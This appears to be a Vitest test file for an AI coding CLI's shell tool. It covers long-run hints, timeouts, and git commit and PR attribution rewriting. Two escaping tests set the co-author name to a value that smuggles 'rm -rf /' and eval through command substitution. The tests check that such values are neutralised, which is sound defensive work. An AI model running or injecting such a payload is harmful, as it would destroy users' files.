          version: 1,
          outcome: 'completed',
          notices: [expect.stringContaining(`${HINT} 60s`)],
        });
        expect(result.llmContent).toContain(`${HINT} 60s`);
      };

      it('appends the long-run hint when a foreground command runs ≥ 60s', async () => {
        const result = await runFor(60_000, 'pytest -q', 'all green');
        expectText(result.llmContent, [
          'this foreground command ran for 60s',
          'is_background: true',
          '/tasks',
        ]);
      });

      it('appends the hint when a successful foreground command with empty output runs ≥ 60s', async () => {
        // Write-only commands (`tar czf`, `cp -r`, `dd`) often exit 0 silently,
        // leaving the non-debug `returnDisplayMessage` '': the hint is the only
        // TUI line, and the user who waited 60s should see it too.
        const result = await runFor(65_000, 'write-to-disk.sh', '');
        expect(result.llmContent).toContain(`${HINT} 65s`);
        expect(shellResultText(result.returnDisplay)).toContain(`${HINT} 65s`);
      });

      it('omits the hint when a foreground command finishes under threshold', async () => {
        const result = await runFor(5_000, 'echo hi', 'hi');
        expectText(result.llmContent, [], [HINT, 'is_background: true']);
      });

      it('appends the hint when a long-running foreground command exits non-zero', async () => {
        // "Ran but failed": `error` is reserved for spawn/setup failures (see
        // shellExecutionService.ts), so exit N leaves `error: null`. Blocked
        // >60s on a failure, "background it next time" still applies.
        const result = await runFor(75_000, 'flaky.sh', {
          output: '',
          exitCode: 1,
          error: null,
        });
        expectText(result.llmContent, [
          'Exit Code: 1',
          'this foreground command ran for 75s',
        ]);
      });

      it('omits the hint on aborted commands (timeout / user-cancel paths surface their own messaging)', async () => {
        // `tail -f`, not `sleep N`, so the sleep validator doesn't reject it at
        // build time.
        const result = await runFor(120_000, 'tail -f /tmp/never.log', {
          output: '',
          exitCode: null,
          aborted: true,
        });
        expectText(result.llmContent, ['Command was cancelled'], [HINT]);
      });

      it('omits the hint on the timeout path (combinedSignal aborted, signal not)', async () => {
        // `aborted: true` above is the user-cancel branch. The TIMEOUT branch
        // (`combinedSignal.aborted && !signal.aborted`) needs an aborted
        // combined signal, pinned so flipping the suppression check
        // (`!result.aborted` → `!combinedSignal.aborted`) fails loudly.
        const userAbort = new AbortController();
        stubAbortSignal(fakeSignal(false), timedOutSignal());

        const promise = build('tail -f /tmp/never.log', {
          timeout: 60_000,
        }).execute(userAbort.signal);
        await vi.advanceTimersByTimeAsync(60_000);
        resolveShellExecution({
          output: 'partial',
          exitCode: null,
          aborted: true,
        });
        const result = await promise;

        expect(result.llmContent).toContain('Command timed out after 60000ms');
        expect(result.error?.type).toBe(ToolErrorType.EXECUTION_TIMEOUT);
        expect(result.llmContent).not.toContain(HINT);
      });

      it('omits the hint when the process was killed by an external signal (SIGTERM / OOM / etc.)', async () => {
        // `aborted` is set only when our AbortSignal fired, so SIGTERM from
        // container shutdown, k8s eviction, the OOM killer or a sibling reaping
        // the group is non-aborted; the process didn't finish, so "background
        // it next time" doesn't apply. (Numeric signal code: SIGTERM = 15.)
        const result = await runFor(
          75_000,
          'tail -f /tmp/never.log',
          SIGTERMED,
        );
        // Falls through to the normal result formatter (non-aborted).
        expectText(result.llmContent, ['Signal: 15'], [HINT]);
      });

      it('appends the hint when PTY reports a clean exit with signal 0', async () => {
        const result = await runFor(60_000, 'echo hi', {
          output: 'hi',
          exitCode: 0,
          signal: 0,
        });
        expectHintShown(result);
      });

      it('off-by-one: omits the hint at threshold − 1ms', async () => {
        // With the 60_000ms case (which fires) this pins the boundary, so
        // flipping `>=` to `>` fails loudly.
        const result = await runFor(59_999, 'echo hi', 'hi');
        expect(result.llmContent).not.toContain(HINT);
      });

      it('appends the hint AFTER truncation (so it survives `truncateToolOutput`)', async () => {
        // Inside the "Truncated part of the output:" envelope the advisory
        // could read as command output. truncateToolOutput is mocked: real
        // truncation needs a working `fs.writeFile` (the fallback returns no
        // `outputFile`, so the replacement never fires); only ordering matters.
        await spyTruncation({
          content:
            'Tool output was too large and has been truncated.\n[mocked truncated body]',
          outputFile: '/tmp/qwen-temp/shell_mocked.output',
        });

        const result = await runFor(60_000, 'long-output-cmd', 'A'.repeat(500));

        const content = result.llmContent as string;
        const TRUNCATION = 'Tool output was too large and has been truncated.';
        // The envelope proves shell.ts's replacement ran (`outputFile` set).
        expectText(content, [`${HINT} 60s`, TRUNCATION]);
        // Hint AFTER the marker: moving the append back into the non-aborted
        // llmContent builder (wrapped by the envelope) fails here.
        expect(content.indexOf(HINT)).toBeGreaterThan(
          content.indexOf(TRUNCATION),
        );
        expect(result.persistedOutputFiles).toEqual([
          '/tmp/qwen-temp/shell_mocked.output',
        ]);
      });

      it('truncates shell output char-only so the line cap cannot undercut the char budget', async () => {
        // Regression (C2): omitting `lines` fell back to the config line cap
        // (1000), line-truncating many-short-line output (find /, ls -R) within
        // the 30k budget, against the char-only contract: pass lines: Infinity.
        const spy = await spyTruncation();
        const result = await runFor(1_000, 'find /', 'short line\n'.repeat(50));

        expect(spy).toHaveBeenCalledWith(
          expect.anything(),
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            lines: Number.POSITIVE_INFINITY,
            previewChars: 4000,
          }),
        );
        expect(result.persistedOutputFiles).toBeUndefined();
      });

      it('threshold scales with the user-supplied timeout (not the default)', async () => {
        // An explicit 10-min timeout says the command may run long: the
        // threshold is half (300s), so 100s must NOT fire. Going back to the
        // fixed `LONG_RUNNING_FOREGROUND_THRESHOLD_MS` fails this.
        const result = await runFor(100_000, 'pytest --slow', 'all green', {
          timeout: 600_000,
        });
        expect(result.llmContent).not.toContain(HINT);
      });

      describe('foreground timeout resolution (issue #5838)', () => {
        // Precedence: per-call `timeout` > `tools.shell.defaultTimeoutMs` >
        // DEFAULT_FOREGROUND_TIMEOUT_MS (120000). Spying on the
        // `AbortSignal.timeout(...)` it arms pins the choice without waiting.
        const timeoutCfg = () =>
          mockConfig as unknown as { getShellDefaultTimeoutMs: Mock };

        /** Spies on AbortSignal.timeout until this test finishes. */
        const spyTimeout = () => {
          const spy = vi.spyOn(AbortSignal, 'timeout');
          onTestFinished(() => {
            spy.mockRestore();
          });
          return spy;
        };

        it.each<[string, number | undefined, Partial<ShellToolParams>, number]>(
          [
            [
              'uses the per-call timeout param over the configured default',
              300_000,
              { timeout: 60_000 },
              60_000,
            ],
            [
              'falls back to the configured default when no per-call timeout is given',
              300_000,
              {},
              300_000,
            ],
            // DEFAULT_FOREGROUND_TIMEOUT_MS
            [
              'falls back to the built-in default when neither param nor setting is present',
              undefined,
              {},
              120_000,
            ],
          ],
        )('%s', async (_title, configured, params, expected) => {
          timeoutCfg().getShellDefaultTimeoutMs.mockReturnValue(configured);
          const timeoutSpy = spyTimeout();
          await runFg('echo hi', { output: 'hi', exitCode: 0 }, params);
          expect(timeoutSpy).toHaveBeenCalledWith(expected);
        });

        it('disables the timeout when the configured default is 0', async () => {
          timeoutCfg().getShellDefaultTimeoutMs.mockReturnValue(0);
          const timeoutSpy = spyTimeout();
          await runFg('echo hi', { output: 'hi', exitCode: 0 });
          // effectiveTimeout === 0 is falsy, so no timeout signal is armed.
          expect(timeoutSpy).not.toHaveBeenCalled();
        });

        it('does not emit the spurious long-run hint when the timeout is disabled (0)', async () => {
          // Regression: with no "half the timeout", `longRunThresholdFor(0)`
          // returned its 1000ms floor and hinted on every command over ~1s.
          timeoutCfg().getShellDefaultTimeoutMs.mockReturnValue(0);
          // Well past the 1000ms floor that would otherwise trip the hint.
          const result = await runFor(120_000, 'dev-server.sh', 'listening');
          expectText(result.llmContent, [], [HINT, 'is_background: true']);
        });
      });

      it('threshold-scaling positive case: hint DOES fire at the scaled threshold', async () => {
        // Pairs with the negative case: a fixed 60s threshold would pass that
        // one too (no hint at 100s either way), but fails here. Past the 300s
        // scaled threshold.
        const result = await runFor(305_000, 'pytest --slow', 'all green', {
          timeout: 600_000,
        });
        expect(result.llmContent).toContain(`${HINT} 305s`);
      });

      it('hint appears in non-debug returnDisplay (user TUI)', async () => {
        // The user waits for long commands too: the non-debug TUI (default
        // `getDebugMode → false`) gets output + blank line + hint.
        const result = await runFor(60_000, 'pytest -q', 'all green');
        expectHintShown(result);
        // The original output is preserved, not replaced by the hint.
        expectText(shellResultText(result.returnDisplay), [
          `${HINT} 60s`,
          'all green',
        ]);
      });

      it('hint also appears in debug-mode returnDisplay (mirrors LLM view)', async () => {
        // Same assertion through the debug-mode mirror: both branches re-sync
        // append-style (keeping e.g. the truncation marker), and exercising
        // both guards each from regressing independently.
        (mockConfig.getDebugMode as Mock).mockReturnValue(true);
        const result = await runFor(60_000, 'pytest -q', 'all green');
        expectHintShown(result);
        expect(shellResultText(result.returnDisplay)).toContain(`${HINT} 60s`);
      });

      it('honors the MIN_LONG_RUN_THRESHOLD_MS floor for pathological tiny timeouts', async () => {
        // `longRunThresholdFor(1)` would be `Math.floor(0.5) = 0`, hinting
        // "ran for 0s" on every run; the 1000ms floor prevents it. A 500ms run
        // with `timeout: 1` (mocked `aborted: false` to isolate the threshold
        // from the abort path) must NOT hint if the `Math.max(...)` guard holds.
        const result = await runFor(500, 'echo done', 'done', { timeout: 1 });
        expect(result.llmContent).not.toContain(HINT);
      });

      it('hint survives the error path (appended to error.message)', async () => {
        // `coreToolScheduler` builds the functionResponse from `error.message`
        // (not llmContent) when an error is set, so the hint must be there too.
        // Spawn/setup errors are rarely slow, but slow spawn paths exist (PTY
        // init, remote-fs exec, interposing security scanners).
        const result = await runFor(75_000, 'cmd-that-fails-to-spawn', {
          output: '',
          exitCode: null, // spawn never produced an exit code
          error: new Error('PTY initialization failed after 75s'),
        });
        expectText(result.error?.message, [
          'PTY initialization failed after 75s',
          `${HINT} 75s`,
        ]);
        // A `\n---\n` divider gives consumers (firePostToolUseFailureHook,
        // telemetry grouping, SIEM, hook parsers) an unambiguous boundary, so
        // error matching doesn't absorb the ~400-char advisory.
        expect(result.error?.message).toMatch(
          /PTY initialization failed after 75s\n\n---\n/,
        );
      });

      it('never appends the long-run hint on background commands', async () => {
        // The hint lives only in `executeForeground`; hoisting it into a shared
        // post-execute path would tag every background launch "ran for 0s,
        // consider is_background: true". Its literal `is_background: true` is
        // absent from the background copy, which catches such a leak.
        const result = await runBg('pytest -q');
        expectText(
          result.llmContent,
          ['Background shell started'],
          [HINT, 'is_background: true'],
        );
      });

      it('teaches status-file liveness checking in the launch message', async () => {
        // #7626: with only "read the output file" guidance, the model's sole
        // liveness heuristic became "empty file = dead process", wrong for
        // block-buffering children (Python/ML jobs) whose file stays at 0
        // bytes, which led to duplicate relaunches of running processes.
        const result = await runWithToolCallSource({ kind: 'code_mode' }, () =>
          runBg('python train.py'),
        );
        const text = String(result.llmContent);
        const task = registeredEntry();
        expect(result.projectCodeModeShell?.(text)).toMatchObject({
          task_id: task.shellId,
          output_file: task.outputPath,
          status_file: task.outputPath.replace(/\.output$/, '.status'),
        });
        expect(text).toContain('status file: ');
        expect(text).toMatch(/status file: .*shell-bg_[0-9a-f]+\.status/);
        expectText(text, [
          'Do NOT infer liveness from the output file',
          'block-buffer',
          'python -u',
        ]);
      });
    });

    describe('addCoAuthorToGitCommit', () => {
      const QWEN_TRAILER = expect.stringContaining(
        'Co-authored-by: Qwen-Coder <qwen-coder@alibabacloud.com>',
      );
      const TRAILER = expect.stringContaining('Co-authored-by:');
      const NO_TRAILER = expect.not.stringContaining('Co-authored-by:');

      it.each<[string, string, unknown]>([
        ...rowsOf(QWEN_TRAILER, {
          'should add co-author to git commit with double quotes':
            'git commit -m "Initial commit"',
          'should add co-author to git commit with single quotes':
            "git commit -m 'Fix bug'",
          'should handle git commit with additional flags':
            'git commit -a -m "Add feature"',
          'should handle git commit with combined short flags like -am':
            'git commit -am "Add feature"',
          'should handle git commit with escaped quotes in message':
            'git commit -m "Fix \\"quoted\\" text"',
          'should add co-author to git commit with multi-line message': `git commit -m "Fix bug

 This is a detailed description
 spanning multiple lines"`,
          // Bash accepts `-mfoo`; the old regex required whitespace after `-m`
          // and silently skipped `git commit -m"msg"`.
          'should add co-author to git commit -m"msg" shorthand (no space)':
            'git commit -m"Quick fix"',
        }),
        [
          'should not modify non-git commands',
          'npm install',
          expect.stringContaining('npm install'),
        ],
        [
          'should not modify git commands without -m flag',
          'git commit',
          expect.stringContaining('git commit'),
        ],
        ...rowsOf(NO_TRAILER, {
          // `cd /elsewhere && git commit` may commit into another repo; without
          // resolving the target we can't snapshot pre-HEAD or write notes
          // there, so the rewrite is skipped.
          'should NOT add co-author when git commit is preceded by cd':
            'cd /tmp/test && git commit -m "Test commit"',
          // Embedded `..` (`cd foo/../../escape`) escapes like a leading `..`;
          // accepting it would trailer a commit landing in another repo.
          'should NOT add co-author for cd with embedded .. (escapes via traversal)':
            'cd foo/../../escape && git commit -m "Test"',
          // `cd ..` could escape the repo root: conservative shift.
          'should NOT add co-author for cd .. && git commit (could escape repo)':
            'cd .. && git commit -m "Test commit"',
          // `cd $HOME` lands wherever $HOME points. Default `shell-quote`
          // collapses `$HOME` to '' and the `target.includes('$')` check
          // silently fails; the env-preserving parse keeps `$NAME` literal.
          'should NOT add co-author for cd $HOME && git commit (env-var target)':
            'cd $HOME && git commit -m "elsewhere"',
          'should NOT add co-author for cd $REPO_ROOT && git commit (env-var target)':
            'cd $REPO_ROOT && git commit -m "elsewhere"',
          // `git -C <path> commit` runs in <path>: same risk as cd. Also the
          // attached `-C/path` token and `--git-dir=` / `--work-tree=` forms.
          'should NOT add co-author for git -C /tmp/other commit':
            'git -C /tmp/other commit -m "Other"',
          'should NOT add co-author for git -C/tmp/other commit (attached)':
            'git -C/tmp/other commit -m "Other"',
          'should NOT add co-author for git --git-dir=/tmp/other/.git commit':
            'git --git-dir=/tmp/other/.git commit -m "Other"',
          'should NOT add co-author for git --work-tree=/tmp/other commit':
            'git --work-tree=/tmp/other commit -m "Other"',
          // `shell-quote` parses an unresolved env-var or substitution as '',
          // indistinguishable from `-C ""`; treating it as a no-op would
          // trailer `git -C $HOME commit` in another repo. Skipping beats the
          // rare `-C $PWD` miss.
          'should NOT add co-author for git -C $HOME commit (env-var/empty target)':
            'git -C $HOME commit -m "elsewhere"',
          'should NOT add co-author for git -C "" commit (env-var/empty target)':
            'git -C "" commit -m "literal empty"',
          // Quoted "git commit" should not look like an executed commit.
          'should NOT add co-author when git commit appears only inside quoted text':
            'echo "git commit -m foo"',
        }),
        ...rowsOf(TRAILER, {
          // `cd subdir && git commit` stays in the repo and is common; the old
          // blanket "any cd shifts cwd" gate broke it. Only absolute, `..`,
          // env-var etc. targets count as shifted.
          'should add co-author for cd subdir && git commit (relative same-repo)':
            'cd src && git commit -m "Test commit"',
          // `env` is a wrapper like `sudo`/`command` that also takes
          // `KEY=VALUE` argv entries; unhandled, the regex took `KEY=VALUE`
          // as the program.
          'should add co-author when git commit is wrapped in env KEY=VAL':
            'env GIT_COMMITTER_DATE=now git commit -m "Test commit"',
          // `env -u NAME` takes a value that tokeniseSegment must skip, or NAME
          // masks the real `git commit` as the program.
          'should add co-author when git commit is wrapped in env -u NAME':
            'env -u GIT_AUTHOR_DATE git commit -m "Test commit"',
          // A cd AFTER an in-cwd commit doesn't matter: the commit already
          // landed.
          'should add co-author when cd comes AFTER git commit':
            'git commit -m "Test" && cd /tmp/test',
          // Global flags (`-c`, `--no-pager`) push the subcommand past index
          // 1; a fixed arg1 check used to silently skip these.
          'should add co-author for git -c key=val commit':
            'git -c user.email=x@y commit -m "Test"',
          'should add co-author for git --no-pager commit':
            'git --no-pager commit -m "Test"',
          // Common real-world prefixes (env assignment, `sudo`) must still
          // attribute.
          'should add co-author when git commit is prefixed with env vars':
            'GIT_COMMITTER_DATE=now git commit -m "Test"',
          'should add co-author when git commit is prefixed with sudo':
            'sudo git commit -m "Test"',
          // `sudo -u user git commit` puts the program at [3]; a flag-only
          // consumer would leave `user` standing in for the program.
          'should add co-author for sudo with value-taking flag (-u user)':
            'sudo -u other git commit -m "Test"',
          // `--message` is git's documented long alias for `-m`.
          'should add co-author for git commit --message "..."':
            'git commit --message "Test commit"',
          'should add co-author for git commit --message="..."':
            'git commit --message="Test commit"',
        }),
      ])('%s', async (_title, command, expected) => {
        await spawnedCommand(command);
        expectSpawned(expected);
      });

      it.each<[string, object, string, unknown]>([
        // Commit attribution is independent of PR attribution: commit off
        // skips the trailer even with pr on.
        [
          'should not add co-author when only pr is enabled (commit off)',
          { commit: false, pr: true },
          'git commit -m "Initial commit"',
          NO_TRAILER,
        ],
        [
          'should not add co-author when disabled in config',
          { commit: false, pr: false },
          'git commit -m "Initial commit"',
          expect.stringContaining('git commit -m "Initial commit"'),
        ],
        [
          'should use custom name and email from config',
          {
            commit: true,
            pr: true,
            name: 'Custom Bot',
            email: 'custom@example.com',
          },
          'git commit -m "Test commit"',
          expect.stringContaining(
            'Co-authored-by: Custom Bot <custom@example.com>',
          ),
        ],
      ])('%s', async (_title, coAuthor, command, expected) => {
        (mockConfig.getGitCoAuthor as Mock).mockReturnValue({
          name: 'Qwen-Coder',
          email: 'qwen-coder@alibabacloud.com',
          ...coAuthor,
        });
        await spawnedCommand(command);
        expectSpawned(expected);
      });

      // `GIT_DIR=...` and friends redirect git to another repo; trailering
      // that commit would corrupt a repo the user didn't expect us to touch.
      it.each([
        ['GIT_DIR', 'GIT_DIR=/tmp/other/.git git commit -m "msg"'],
        ['GIT_WORK_TREE', 'GIT_WORK_TREE=/tmp/other git commit -m "msg"'],
        ['GIT_COMMON_DIR', 'GIT_COMMON_DIR=/tmp/other git commit -m "msg"'],
        [
          'GIT_INDEX_FILE',
          'GIT_INDEX_FILE=/tmp/other/index git commit -m "msg"',
        ],
        [
          'env-wrapped GIT_DIR',
          'env GIT_DIR=/tmp/other/.git git commit -m "msg"',
        ],
        // GNU coreutils 8.30+ `env -C DIR` / `--chdir` relocates cwd before
        // exec, the same contract as `cd /elsewhere && git commit`.
        ['env -C', 'env -C /tmp/other git commit -m "msg"'],
        ['env --chdir', 'env --chdir /tmp/other git commit -m "msg"'],
        // `shell-quote` keeps `--chdir=/tmp` and `-C/tmp` as single tokens,
        // which a bare-flag membership check misses, trailering `sudo
        // --chdir=/tmp git commit` / `env -C/tmp git commit` in the wrong repo.
        ['env --chdir=', 'env --chdir=/tmp/other git commit -m "msg"'],
        ['env -C attached', 'env -C/tmp/other git commit -m "msg"'],
        ['sudo --chdir=', 'sudo --chdir=/tmp/other git commit -m "msg"'],
        ['sudo -D attached', 'sudo -D/tmp/other git commit -m "msg"'],
      ])(
        'should NOT add co-author for repo-redirecting %s assignment',
        async (_label, command) => {
          expect(await spawnedCommand(command)).not.toContain(
            'Co-authored-by:',
          );
        },
      );

      // GIT_AUTHOR_DATE / GIT_COMMITTER_DATE etc. tweak metadata without
      // relocating the repo, so attribution still applies.
      it('should still add co-author with benign GIT_COMMITTER_DATE assignment', async () => {
        expect(
          await spawnedCommand(
            'GIT_COMMITTER_DATE="2026-01-01T00:00:00Z" git commit -m "Test commit"',
          ),
        ).toContain('Co-authored-by:');
      });

      // `git -C .` / `-C ./` / `-C.` don't change cwd; the old "any -C shifts"
      // rule silently skipped what is basically a plain `git commit`.
      it.each([
        ['git -C . commit', 'git -C . commit -m "in cwd"'],
        ['git -C ./ commit', 'git -C ./ commit -m "in cwd"'],
        ['git -C. commit (attached)', 'git -C. commit -m "in cwd"'],
      ])('should add co-author for %s', async (_label, command) => {
        expect(await spawnedCommand(command)).toContain('Co-authored-by:');
      });

      // In `git commit -m "real" # -m "fake"`, `lastMatchOf` would pick the
      // comment's `-m`, a flag bash discards, leaving the commit unattributed;
      // unquoted-`#` truncation keeps the rewrite on the live part.
      it('should add co-author for git commit followed by # comment', async () => {
        const observed = await spawnedCommand(
          'git commit -m "real" # -m "fake"',
        );
        // The trailer lands in the live `-m "real"` body, BEFORE the `#`.
        expect(observed).toContain('Co-authored-by:');
        const realIdx = observed.indexOf('-m "real');
        const hashIdx = observed.indexOf(' # ');
        const coAuthorIdx = observed.indexOf('Co-authored-by:');
        expect(realIdx).toBeGreaterThanOrEqual(0);
        expect(hashIdx).toBeGreaterThan(realIdx);
        expect(coAuthorIdx).toBeGreaterThan(realIdx);
        expect(coAuthorIdx).toBeLessThan(hashIdx);
      });

      // A `#` inside a quoted body is not a comment: `#123` must stay in the
      // body with the trailer appended inside it.
      it('should add co-author for git commit -m with # inside body', async () => {
        const observed = await spawnedCommand(
          'git commit -m "fix #123 add feature"',
        );
        expectText(observed, ['Co-authored-by:', '#123']);
      });

      // `git interpret-trailers` only recognises trailers at the end of the
      // *last* `-m`, so the rewrite targets the last match.
      it('should add Co-authored-by trailer to the LAST -m when multiple are present', async () => {
        const observed = await spawnedCommand(
          'git commit -m "Title" -m "Body line 1"',
        );
        // `Body line 1` and the trailer share the second `-m`'s closing quote.
        expect(observed).toMatch(
          /-m\s+"Body line 1\s+Co-authored-by: Qwen-Coder <qwen-coder@alibabacloud\.com>"/s,
        );
        // And the first -m's title is unchanged.
        expect(observed).toMatch(/-m\s+"Title"\s/);
      });

      // A literal `-m '...'` inside the quoted body could be taken for a later
      // argument, splicing the trailer mid-message and breaking the quoting.
      it('should not be fooled by a literal -m token inside the quoted message body', async () => {
        const observed = await spawnedCommand(
          'git commit -m "docs mention -m \'flag\' for completeness"',
        );
        // The body survives intact; the trailer lands after it, just before
        // the outer closing quote.
        expect(observed).toContain(
          "-m \"docs mention -m 'flag' for completeness",
        );
        expect(observed).toMatch(
          /docs mention -m 'flag' for completeness\s+Co-authored-by:[^"]+"/s,
        );
      });

      // A later `git tag -m "..."` in the same compound was mistaken for the
      // commit message when the regex matched across the whole command.
      it('should target the commit message, not a later git tag -m in the same chain', async () => {
        const observed = await spawnedCommand(
          'git commit -m "fix" && git tag -a v1 -m "release notes"',
        );
        expect(observed).toMatch(/git commit -m "fix\s+Co-authored-by:[^"]+"/s);
        // The tag annotation is left exactly as written, no trailer spliced in.
        expect(observed).toContain('git tag -a v1 -m "release notes"');
        const tagMatch = observed.match(/git tag .*-m "([^"]*)"/);
        expect(tagMatch?.[1]).toBe('release notes');
      });

      // The tool description recommends `git commit -m "$(cat <<'EOF' ...
      // EOF)"`; its nested `"` would make the regex splice the trailer
      // mid-substitution and break the command, so it bails.
      it('should NOT rewrite -m bodies that contain $(...) command substitution', async () => {
        const command =
          'git commit -m "$(cat <<\'EOF\'\nfix: title\n\ndetails\nEOF\n)"';
        const observed = await spawnedCommand(command);
        // The original command must reach the executor unchanged.
        expect(observed).toBe(command);
        expect(observed).not.toContain('Co-authored-by:');
      });

      // Bash's `'\''` (close-escape-reopen) form is one logical body: the
      // trailer lands at the FINAL closing `'`, not inside the escape.
      // Mirrors the bodySinglePattern in addAttributionToPR.
      it("should append trailer after the final ' in -m 'don'\\''t' apostrophe-escape", async () => {
        const observed = await spawnedCommand("git commit -m 'don'\\''t'");
        expect(observed).toMatch(
          /git commit -m 'don'\\''t[\s\S]*Co-authored-by:[^']*'/,
        );
      });

      // Unescaped `$()`, backticks or `"` in the co-author name would break
      // the user-approved `git commit` or run as command substitution.
      it('should escape shell metacharacters in name/email', async () => {
        setCoAuthor('Bot $(rm -rf /) `eval` "danger"');

        const observedCmd = await spawnedCommand('git commit -m "msg"');
        // Each metacharacter is escaped, and the `-m "..."` pair stays closed.
        expectText(observedCmd, ['\\$', '\\`', '\\"']);
        expect(observedCmd).toMatch(/-m\s+".+"/s);
      });

      describe('attachCommitAttribution note failure warning', () => {
        // Once the scheduler's error gate stands down for the marked body (its
        // identity check runs after the appends, so it never sees the growth),
        // this warning is the only bound on that text: the exception text is
        // capped at 120 chars, the full cause stays in the debug log.
        it('caps the note-failure exception text at 120 characters', async () => {
          const longMessage = `notes exploded: ${'x'.repeat(300)}`;
          const result = await commitWithNoteFailure(longMessage);

          for (const text of [
            String(result.llmContent),
            shellResultText(result.returnDisplay),
          ]) {
            expectText(
              text,
              [`AI attribution note skipped: ${longMessage.slice(0, 120)}.`],
              [longMessage.slice(0, 200)],
            );
          }
        });
      });
    });

    describe('addAttributionToPR', () => {
      const ATTRIBUTION = 'Generated with Qwen Code';
      const runPr = (command: string) =>
        spawnedCommand(command, { waitForSpawn: true });
      const lastSpawnedCommand = () => {
        const calls = mockShellExecutionService.mock.calls;
        return calls[calls.length - 1]?.[0] as string;
      };

      // `--body-file` (a file), `--fill` (commit messages) and bare `gh pr
      // create` (editor) have no body argv; rewriting would mutate the user's
      // file or break the editor flow, so the command is left untouched and a
      // debug warning (QWEN_DEBUG_LOG_FILE) surfaces the skip.
      it.each([
        ['--body-file', 'gh pr create --title "x" --body-file /tmp/body.md'],
        ['--fill', 'gh pr create --title "x" --fill'],
        ['no body flag (editor)', 'gh pr create --title "x"'],
      ])(
        'should leave gh pr create %s unchanged (non-inline-body flow)',
        async (_label, command) => {
          const observed = await runPr(command);
          expect(observed).toBe(command);
          expect(observed).not.toContain(ATTRIBUTION);
        },
      );

      it.each<[string, string, boolean]>([
        ...rowsOf(true, {
          // `gh pr new` is a documented alias for `gh pr create`, and `-b` for
          // `--body`; without explicit handling the rewrite silently misses
          // them.
          'should append attribution to `gh pr new --body "..."` (alias form)':
            'gh pr new --title "x" --body "Summary"',
          'should append attribution to gh pr create -b "..." (short form)':
            'gh pr create --title "x" -b "Summary"',
          'should append attribution to gh pr create --body when pr enabled':
            'gh pr create --title "x" --body "Summary"',
          // `gh --repo owner/repo pr create` shifts pr/create past the fixed
          // `tokens[1]/tokens[2]` slots a literal-position check looks at.
          'should append attribution when gh has global flags before pr create':
            'gh --repo owner/repo pr create --title "x" --body "Summary"',
          // The common `--body=value` form; the old `\s+` separator missed it.
          'should append attribution to --body="..." equals-sign form':
            'gh pr create --title "x" --body="Summary"',
        }),
        // Quoted "gh pr create" should not look like an executed PR command.
        [
          'should NOT rewrite when gh pr create appears only inside quoted text',
          'echo "gh pr create --title x --body \\"Summary\\""',
          false,
        ],
      ])('%s', async (_title, command, attributed) => {
        await runPr(command);
        expectSpawned(
          attributed
            ? expect.stringContaining(ATTRIBUTION)
            : expect.not.stringContaining(ATTRIBUTION),
        );
      });

      // Same `$(...)` bailout as addCoAuthorToGitCommit: a heredoc
      // body must not have the trailer spliced in mid-substitution.
      it('should NOT rewrite --body that contains $(...) command substitution', async () => {
        const command =
          'gh pr create --title "x" --body "$(cat <<\'EOF\'\nSummary\nEOF\n)"';
        const observed = await runPr(command);
        expect(observed).toBe(command);
        expect(observed).not.toContain(ATTRIBUTION);
      });

      // Without segment scoping the body regex would match curl's same-shaped
      // `-b "..."` cookie flag and inject attribution there, breaking curl.
      it('should NOT match -b in earlier non-gh segments of a compound', async () => {
        const observed = await runPr(
          'curl -b "session=abc" https://example.com && gh pr create --title "x" --body "summary"',
        );
        // curl's cookie is preserved; the trailer lands in gh's --body.
        expect(observed).toContain('curl -b "session=abc"');
        expect(observed).toMatch(
          /gh pr create --title "x" --body "summary[\s\S]*Generated with Qwen Code"/,
        );
      });

      // A `-b 'flag'` mention inside the outer `--body "..."` must not be taken
      // as the body: the trailer would land mid-body, corrupting the approved
      // command. Mirrors addCoAuthorToGitCommit's nested-match check.
      it('should pick the OUTER --body when an inner -b appears in body text', async () => {
        await runPr(
          'gh pr create --title "x" --body "docs mention -b \'flag\' here"',
        );
        const cmd = lastSpawnedCommand();
        // After the outer body's closing `"`, not between `flag` and `here`.
        expect(cmd).toMatch(
          /--body "docs mention -b 'flag' here[\s\S]*Generated with Qwen Code"/,
        );
        expect(cmd).not.toMatch(
          /-b 'flag[\s\S]*Generated with Qwen Code[\s\S]*' here"/,
        );
      });

      // gh uses the *last* `--body`; splicing into the first silently drops
      // attribution. Mirrors addCoAuthorToGitCommit's last-match behaviour.
      it('should target the LAST --body when gh pr create has multiple', async () => {
        await runPr(
          'gh pr create --title "x" --body "ignored" --body "real summary"',
        );
        const cmd = lastSpawnedCommand();
        expect(cmd).toMatch(
          /--body "ignored" --body "real summary[\s\S]*Generated with Qwen Code/,
        );
        expect(cmd).not.toMatch(
          /--body "ignored[\s\S]*Generated with Qwen Code[\s\S]*" --body/,
        );
      });

      it('should skip PR attribution when pr is off even if commit is on', async () => {
        // Commit and PR toggles must be independent.
        (mockConfig.getGitCoAuthor as Mock).mockReturnValue({
          commit: true,
          pr: false,
          name: 'Qwen-Coder',
          email: 'qwen-coder@alibabacloud.com',
        });

        await runPr('gh pr create --title "x" --body "Summary"');

        expectSpawned(expect.not.stringContaining(ATTRIBUTION));
      });

      // An unescaped `"`, `$` or backtick in the generator name would break
      // the approved `gh pr create` or run as command substitution; the fix
      // shell-escapes the appended text for the surrounding quote style.
      it('should escape generator names with shell metacharacters in double-quoted body', async () => {
        setCoAuthor('Bot $(rm -rf /) "danger" `eval`');
        // The generator name only reaches the attribution when shots > 0.
        mockConfig.getCommitAttributionService().incrementPromptCount();

        const observedCmd = await runPr(
          'gh pr create --title "x" --body "Summary"',
        );
        // Each metacharacter is escaped, and the `--body` quote still closes
        // (`s` flag: the attribution adds newlines).
        expectText(observedCmd, ['\\$', '\\"', '\\`']);
        expect(observedCmd).toMatch(/--body\s+".+"/s);
      });

      it('should escape single-quoted body containing apostrophes in generator name', async () => {
        setCoAuthor("O'Brien-Bot");
        mockConfig.getCommitAttributionService().incrementPromptCount();

        const observedCmd = await runPr(
          "gh pr create --title 'x' --body 'Summary'",
        );
        // The bash close-escape-reopen trick yields `'\''` in place of `'`.
        expect(observedCmd).toContain("O'\\''Brien-Bot");
      });

      // A body already in bash's `'\''` form is one argument: the attribution
      // appends after the full body, not after the first quote segment.
      it("should match the full body across '\\\\'' apostrophe escapes", async () => {
        const observed = await runPr(
          "gh pr create --title 'x' --body 'don'\\''t break me'",
        );
        expect(observed).toContain("don'\\''t break me");
        expect(observed).toMatch(
          /don'\\''t break me[\s\S]*Generated with Qwen Code/,
        );
      });
    });

    describe('foreground → background promote (#3831 PR-2)', () => {
      it("exposes a promote AbortController whose signal is wired into ShellExecutionService.execute's combined signal", async () => {
